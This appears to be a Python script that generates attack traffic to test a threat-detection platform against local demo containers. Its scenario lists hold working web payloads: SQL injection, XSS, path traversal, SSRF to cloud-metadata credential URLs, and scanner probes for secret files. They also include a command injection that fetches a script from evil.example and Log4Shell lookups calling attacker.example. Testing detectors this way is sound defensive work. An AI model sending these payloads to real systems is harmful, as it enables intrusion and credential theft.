#!/usr/bin/env python3
"""Attack simulator for the Dual-Layer AI Threat Detection Platform (stdlib only).

Web layer — real HTTP traffic against demo-nginx (whose access.log the backend tails):
    python dev-log/simulate.py --scenario mixed
    python dev-log/simulate.py --scenario sqli --count 40
    python dev-log/simulate.py --scenario flood --count 400 --concurrency 16

Without Docker/nginx — post synthetic combined-log lines straight to the ingest API:
    python dev-log/simulate.py --scenario mixed --mode api --api http://localhost:8000

Network layer — run the bundled eve.json samples through Engine A:
    python dev-log/simulate.py --network-demo
    python dev-log/simulate.py --network-demo --sample ctu13_donbot_botnet_eve.json --bundle fpr05

Only point this at systems you own (default targets are the local demo containers).
"""
from __future__ import annotations

import argparse
import json
import random
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timezone

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
]
SCANNERS = ["sqlmap/1.8.11#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)",
            "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)", "gobuster/3.6", "Fuzz Faster U Fool v2.1.0"]
q = urllib.parse.quote

SCENARIOS: dict[str, list[str]] = {
    "normal": ["/", "/static/css/site.css", "/products/shoes/1042", "/products/books/77", "/search?q=red+shoes",
               "/search?q=O%27Reilly+python", "/api/v1/items?page=2&limit=20", "/about", "/favicon.ico", "/robots.txt",
               "/search?q=select+a+size&page=2"],
    "sqli": [f"/search?q={q(p)}" for p in ["' OR '1'='1", "1' UNION SELECT username,password FROM users-- -",
                                           "1' AND SLEEP(5)#", "admin'--", "1;DROP TABLE users",
                                           "-1 UnIoN SeLeCt 1,2,group_concat(table_name) from information_schema.tables"]]
            + ["/products/1%27%20or%201=1--", "/api/v1/items?id=1%20AND%20extractvalue(1,concat(0x7e,database()))"],
    "xss": [f"/search?q={q(p)}" for p in ["<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>",
                                          "\"><svg/onload=alert(1)>", "javascript:alert(1)", "<details open ontoggle=prompt(1)>"]],
    "traversal": ["/download?file=../../../../etc/passwd", "/static/..%2f..%2f..%2fetc%2fpasswd",
                  "/download?file=..\\..\\..\\windows\\win.ini", "/index.php?page=php://filter/convert.base64-encode/resource=index.php",
                  "/files/%252e%252e%252fetc%252fpasswd", "/download?file=../../../../proc/self/environ"],
    "cmdi": [f"/api/ping?host={q('127.0.0.1' + p)}" for p in [";cat /etc/passwd", "| id", "`whoami`", "$(uname -a)",
                                                              "&& wget http://evil.example/x.sh -O /tmp/x", ";${IFS}cat${IFS}/etc/passwd"]],
    "log4shell": [f"/?x={q('${jndi:ldap://attacker.example:1389/a}')}", f"/api/v1/login?user={q('${${lower:j}ndi:ldap://x.attacker.example/b}')}",
                  f"/search?q={q('${jndi:dns://attacker.example/c}')}"],
    "ssrf": [f"/fetch?url={q(p)}" for p in ["http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                                            "http://127.0.0.1:6379/", "gopher://127.0.0.1:25/_HELO", "file:///etc/passwd",
                                            "http://metadata.google.internal/computeMetadata/v1/"]],
    "scanner": ["/.env", "/.git/config", "/wp-login.php", "/wp-config.php.bak", "/phpmyadmin/index.php", "/backup.sql",
                "/.aws/credentials", "/server-status", "/actuator/env", "/phpinfo.php", "/.DS_Store", "/config.json",
                "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/.htpasswd", "/xmlrpc.php", "/shell.php", "/HNAP1/"],
}
SCENARIOS["flood"] = SCENARIOS["normal"]
ATTACKS = ["sqli", "xss", "traversal", "cmdi", "log4shell", "ssrf", "scanner"]


def rand_ip(private: bool = False) -> str:
    if private:
        return f"10.{random.randint(0, 20)}.{random.randint(0, 255)}.{random.randint(2, 254)}"
    while True:
        a = random.randint(11, 223)
        if a not in (127, 169, 172, 192):
            return f"{a}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"


def plan(scenario: str, count: int) -> list[tuple[str, str, str]]:
    """List of (ip, uri, user_agent)."""
    out = []
    if scenario == "mixed":
        for _ in range(max(count, 60)):
            r = random.random()
            if r < 0.6:
                out.append((rand_ip(random.random() < 0.2), random.choice(SCENARIOS["normal"]), random.choice(BROWSERS)))
        attackers = {k: rand_ip() for k in ATTACKS}
        for k, ip in attackers.items():
            ua = random.choice(SCANNERS) if k in ("sqli", "scanner") else random.choice(BROWSERS)
            out += [(ip, u, ua) for u in SCENARIOS[k]]
        flood_ip = rand_ip()
        out += [(flood_ip, random.choice(SCENARIOS["normal"]), "python-requests/2.32.3") for _ in range(150)]
        random.shuffle(out)
        return out
    if scenario == "flood":
        ip = rand_ip()
        return [(ip, random.choice(SCENARIOS["normal"]), "python-requests/2.32.3") for _ in range(count)]
    ip = rand_ip(scenario == "normal" and random.random() < 0.3)
    uris = SCENARIOS[scenario]
    ua_pool = SCANNERS if scenario in ("scanner", "sqli") else BROWSERS
    return [((rand_ip() if scenario == "normal" else ip), uris[i % len(uris)], random.choice(ua_pool)) for i in range(count)]


def send_http(target: str, item: tuple[str, str, str], timeout: float) -> int:
    ip, uri, ua = item
    req = urllib.request.Request(target.rstrip("/") + uri, headers={"User-Agent": ua, "X-Forwarded-For": ip})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception:
        return 0


def as_log_line(item: tuple[str, str, str], status: int = 200) -> str:
    ip, uri, ua = item
    ts = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{ts}] "GET {uri} HTTP/1.1" {status} {random.randint(200, 6000)} "-" "{ua}"'


def post_json(url: str, payload: dict | None = None, form: dict | None = None, api_key: str | None = None) -> dict:
    headers = {"X-API-Key": api_key} if api_key else {}
    if form is not None:
        data = urllib.parse.urlencode(form).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    else:
        data = json.dumps(payload).encode()
        headers["Content-Type"] = "application/json"
    with urllib.request.urlopen(urllib.request.Request(url, data=data, headers=headers, method="POST"), timeout=60) as r:
        return json.loads(r.read())


def get_json(url: str) -> dict:
    with urllib.request.urlopen(url, timeout=30) as r:
        return json.loads(r.read())


def network_demo(api: str, sample: str | None, bundle: str, api_key: str | None) -> None:
    samples = get_json(f"{api}/api/v1/network/samples")["samples"]
    names = [sample] if sample else [s["name"] for s in samples if s["kind"] == "eve"
                                      and any(k in s["name"] for k in ("ssh_bruteforce", "neutrino", "donbot", "ctu13_benign"))]
    for name in names:
        job = post_json(f"{api}/api/v1/network/analyze-eve", form={"sample": name, "bundle": bundle}, api_key=api_key)
        print(f"[network] {name}: job {job['id']} queued")
        for _ in range(240):
            j = get_json(f"{api}/api/v1/network/jobs/{job['id']}")
            if j["status"] in ("done", "failed"):
                break
            time.sleep(0.5)
        s = j.get("summary", {})
        print(f"          status={j['status']} flows={s.get('flows')} incidents={s.get('incidents')} "
              f"fusion={s.get('fusion_counts')} severity={s.get('severity_counts')}"
              + (f" error={j.get('error')}" if j["status"] == "failed" else ""))


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--scenario", choices=list(SCENARIOS) + ["mixed"], default="mixed")
    ap.add_argument("--count", type=int, default=30)
    ap.add_argument("--target", default="http://localhost:8081", help="demo-nginx base URL")
    ap.add_argument("--mode", choices=["http", "api"], default="http")
    ap.add_argument("--api", default="http://localhost:8000")
    ap.add_argument("--api-key", default=None)
    ap.add_argument("--concurrency", type=int, default=8)
    ap.add_argument("--delay", type=float, default=0.0, help="seconds between requests (http mode, per worker)")
    ap.add_argument("--network-demo", action="store_true")
    ap.add_argument("--sample", default=None)
    ap.add_argument("--bundle", default="fpr02")
    ap.add_argument("--seed", type=int, default=None)
    args = ap.parse_args()
    if args.seed is not None:
        random.seed(args.seed)

    if args.network_demo:
        network_demo(args.api.rstrip("/"), args.sample, args.bundle, args.api_key)
        return

    items = plan(args.scenario, args.count)
    t0 = time.time()
    if args.mode == "api":
        sent = 0
        for i in range(0, len(items), 500):
            res = post_json(f"{args.api.rstrip('/')}/api/v1/ingest/http-batch",
                            {"lines": [as_log_line(x) for x in items[i:i + 500]]}, api_key=args.api_key)
            sent += res["parsed"]
            print(f"[api] batch {i // 500 + 1}: parsed={res['parsed']} stored={res['stored']} "
                  f"alerts={res['alerts_published']} by_severity={res['by_severity']}")
        print(f"done: {sent} requests in {time.time() - t0:.1f}s")
        return

    def worker(it):
        st = send_http(args.target, it, timeout=5)
        if args.delay:
            time.sleep(args.delay)
        return st

    with ThreadPoolExecutor(max_workers=args.concurrency) as ex:
        statuses = list(ex.map(worker, items))
    ok = sum(1 for s in statuses if s)
    print(f"[http] scenario={args.scenario} sent={len(items)} reached={ok} in {time.time() - t0:.1f}s -> {args.target}")
    if ok == 0:
        print("  target unreachable — is `docker compose up` running? Or use --mode api", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
